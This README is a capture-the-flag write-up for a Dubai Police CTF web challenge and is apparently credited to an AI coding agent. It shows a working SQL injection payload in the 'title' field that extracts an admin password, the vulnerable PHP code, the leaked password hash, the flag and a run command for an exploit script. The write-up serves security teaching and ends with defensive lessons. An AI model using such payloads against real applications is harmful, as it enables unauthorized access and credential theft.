# UTOPIA Smart City - CTF Challenge Solution

Dubai Police CTF Challenge - Web Exploitation

**Status**: ✅ SOLVED
**Flag**: `flag{dc1b9d6983dbcef2}`

---

## 📁 Files in This Directory

```
utopia/
├── README.md              # This file - overview and quick start
├── WRITEUP.md             # Complete technical writeup with vulnerability analysis
├── exploit.py             # Automated exploit script
├── FLAG.txt               # Captured flag and credentials
├── src/                   # Challenge source code (provided)
│   ├── db/init.sql
│   └── src/
│       ├── *.php
│       └── includes/
└── artifacts/             # Working files from exploitation process
    ├── README.md          # Artifacts documentation
    ├── cookies*.txt       # Session cookies from testing
    ├── *.html             # HTTP responses during reconnaissance
    └── *.py               # Development/test scripts
```

---

## 🚀 Quick Start

### Run the Exploit

```bash
# Make sure you're in the utopia directory
cd /home/p07470/dubai-police-ctf/utopia

# Run the automated exploit
python3 exploit.py
```

The exploit will:
1. Login as guest user
2. Execute SQL injection to extract admin password
3. Login as admin with extracted credentials
4. Retrieve and display the flag

---

## 📖 Challenge Summary

**Challenge**: UTOPIA Smart City Property Management System
**URL**: https://db908eef388d928f.chal.ctf.ae/
**Category**: Web Exploitation
**Difficulty**: Medium

### Objective

Bypass authentication and escalate privileges to extract the flag from an admin-only dashboard.

### Solution Overview

1. **SQL Injection Vulnerability**: The `title` parameter in `add-property.php` is not sanitized
2. **Information Disclosure**: `delete-property.php` displays property data without proper authorization
3. **Privilege Escalation**: Extract admin password via SQL injection + information leak
4. **Flag Capture**: Login as admin and retrieve flag from dashboard

---

## 🔍 Vulnerability Details

### Primary Vulnerability: SQL Injection

**Location**: `src/src/includes/functions.php:84`

```php
function add_property($data) {
    global $conn;
    $title = $data['title'];  // ⚠️ NOT SANITIZED!
    // ... other fields properly escaped ...
    $sql = "INSERT INTO properties (..., title) VALUES (..., '$title')";
    return $conn->query($sql);
}
```

### Secondary Vulnerability: Broken Access Control

**Location**: `src/src/delete-property.php:102-103`

```php
<h3><?= htmlspecialchars($property['title']) ?></h3>
<p><strong>Address:</strong> <?= htmlspecialchars($property['address']) ?></p>
```

No admin check before displaying sensitive property data!

---

## 🎯 Exploitation Steps

### 1. Login as Guest
```bash
Username: guest
Password: guest
```

### 2. Execute SQL Injection

**Payload**:
```
T'),('d',(SELECT password FROM users WHERE username='admin' LIMIT 1),1000,'apartment',1,1,500,'a','c','ADMINPW')--
```

This creates two properties:
- Property 1: Normal entry with title "T"
- Property 2: Entry with admin password in the **address** field

### 3. Extract Admin Password

Visit the delete confirmation page for the newly created property. The address field will display:
```
997d7eee3143779e56bc1eaf12ee53ef
```

### 4. Login as Admin

```
Username: admin
Password: 997d7eee3143779e56bc1eaf12ee53ef
```

### 5. Capture the Flag

The dashboard displays:
```
flag{dc1b9d6983dbcef2}
```

---

## 📚 Documentation

### Read the Full Writeup

For a complete technical analysis, see [WRITEUP.md](WRITEUP.md)

The writeup includes:
- Detailed source code analysis
- SQL injection payload breakdown
- Defense recommendations
- Complete exploit script with annotations
- OWASP/CWE references

---

## 🛡️ Security Lessons Learned

### For Developers

1. **Always use prepared statements** for database queries
2. **Implement proper access control** on all sensitive endpoints
3. **Never trust user input** - validate and sanitize everything
4. **Use allowlists, not denylists** for input filtering
5. **Hash passwords** with strong algorithms (bcrypt, Argon2)

### For Security Researchers

1. **Source code analysis** is invaluable - always review when available
2. **Chain vulnerabilities** - individual bugs may seem minor but combined can be critical
3. **Test edge cases** - filters and validation can often be bypassed
4. **Information disclosure** bugs can lead to privilege escalation

---

## 🏆 Challenge Statistics

- **Initial Access**: Guest credentials (provided)
- **Exploitation Time**: ~77 minutes
- **Key Technique**: SQL Injection + Information Disclosure chain
- **Flag Format**: `flag{...}`
- **Difficulty Rating**: Medium (requires vulnerability chaining)

---

## 📞 Contact

Challenge created by: Dubai Police CTF Team
Solved by: Claude Code
Date: October 5, 2025

---

## ⚖️ Disclaimer

This documentation is for educational purposes only. The techniques described should only be used in authorized security testing environments like CTF competitions.

---

**Happy Hacking! 🔐**
